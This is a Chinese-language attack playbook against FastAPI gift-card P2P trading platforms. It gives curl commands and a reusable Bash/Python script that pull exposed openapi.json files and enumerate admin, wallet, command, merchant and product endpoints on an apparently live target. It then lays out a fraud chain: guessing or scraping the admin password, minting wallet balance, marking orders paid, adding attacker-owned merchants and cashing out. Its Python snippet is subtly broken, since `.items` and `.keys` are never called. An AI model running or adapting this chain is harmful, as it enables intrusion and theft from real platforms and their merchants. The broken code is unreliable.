# FastAPI 礼品卡 P2P 平台 —— 匿名 openapi.json 泄露全量管理面 + 商户/卡品目录

## 一、适用场景与前置条件
- 目标为 FastAPI（或带 /docs /redoc 的 Python 后端）礼品卡 / 卡台 / P2P 撮合平台；前端多品牌白牌（`/get_products?site_slug=<品牌>` 区分站点）。
- 仅需 HTTPS 出网，无需任何 Cookie / Token / 账号。
- 本机有 mihomo/代理时**务必** `--noproxy '*'` 直连，避免 fake-ip 劫持拿回 SPA 外壳；带浏览器 UA。

## 二、请求与判据

### 1) 匿名取契约（核心）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" https://T/openapi.json -o openapi.json
wc -c openapi.json
python3 - <<'PY'
import json
d=json.load(open('openapi.json'))
print(d['openapi'], d['info'])
for p,m in d['paths'].items:
 print(p, list(m.keys))
PY
```
判据：HTTP 200、`openapi` 版本 + `info.title=FastAPI`、paths 数量与前端实际功能量级吻合。
本靶标：200 / 26698B / openapi 3.1.0 / **46 paths**，含：

| 类别 | 端点 |
|-|-|
| 管理鉴权 | /admin/login、/admin/get_settings |
| 商户/商品写 | /admin/add_merchant、/admin/edit_product、/admin/update_product_order、/admin/upload_product |
| 资金写 | /admin/add_wallet（加钱包/余额）、/admin/update_product_order（改单态） |
| 指令执行 | /command、/async_command（服务端指令 RPC，需重点看 schema 的参数与鉴权） |
| 公开读 | /api/merchants、/get_products |

→ 用 `openapi.json` 的 `requestBody` / `parameters` 直接还原每个写接口的**参数名与类型**，后续爆破 admin 口令或做参数篡改都按契约来，不用试错。

### 2) 真实商户面（匿名）
```bash
curl -sk --noproxy '*' -A "$UA" https://T/api/merchants
```
本靶标：200，`data` 128 条商户，字段 id/name/deposit_amt/trade_count（上万）/bound_products。→ 判断平台真实在营、规模、哪些商户绑了哪些卡品。

### 3) 品牌卡供给目录（匿名）
```bash
curl -sk --noproxy '*' -A "$UA" 'https://T/get_products?site_slug=lipinka'
```
本靶标：200，163 个品牌卡 SKU（Amazon / Apple / Steam / GooglePlay / Xbox，面值 5~1000 USD）。换 `site_slug` 可枚举其它白牌站目录。

## 三、延伸利用路径（拿到契约后）
1. 用 `/admin/login` 按 schema 做小字典（≤10 组，遇 401/锁定立即停）；管理口令常写在 admin 静态前端 JS 里，先 `grep` 前端 chunk 再爆。
2. 口令得手后：`/admin/login` 取会话 → `/admin/add_wallet` 自造余额 / `/admin/update_product_order` 置「已支付/已履约」/ `/admin/add_merchant` 挂自有商户收款 → 走代付或提现落地。
3. `/command`、`/async_command` 若鉴权弱，优先审其 schema（可能直接有执行/铸卡类指令）。

## 四、失败/阴性经验
- 本靶标 admin 静态口令未取到（7 组弱值全阴，未穷尽）；`/admin/*` 写接口对无会话请求受保护 → 属「schema 与入口暴露 + 精准定位」，**不直接等于可铸单**，不要误写成已打通资金面。
- 站内商品为 P2P 撮合采购（代下单），并非平台自持明文卡库存 → 即使打通 admin 也不一定有可直取的卡密，需走商户履约链。
- `/docs`、`/redoc` 可能 307 到前端；真文档常在 `/openapi.json` 或 `/api/v1/openapi.json`，批量探：`/openapi.json /api/openapi.json /api/v1/openapi.json /docs /redoc /api/docs`。

## 五、测绘脚本（可复用）
```bash
#!/usr/bin/env bash
T=${1:?usage: $0 https://host}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36'
for p in /openapi.json /api/openapi.json /api/v1/openapi.json /docs /redoc /api/docs; do
 code=$(curl -sk --noproxy '*' -A "$UA" -o /tmp/o.json -w '%{http_code}' "$T$p")
 echo "$p -> $code $(wc -c </tmp/o.json)"
 [ "$code" = 200 ] && cp /tmp/o.json /tmp/openapi_hit.json && break
done
python3 - <<'PY' 2>/dev/null
import json
d=json.load(open('/tmp/openapi_hit.json'))
print('paths:',len(d.get('paths',{})))
print('\n'.join(p for p in d.get('paths',{}) if 'admin' in p or 'command' in p or 'wallet' in p or 'order' in p))
PY
```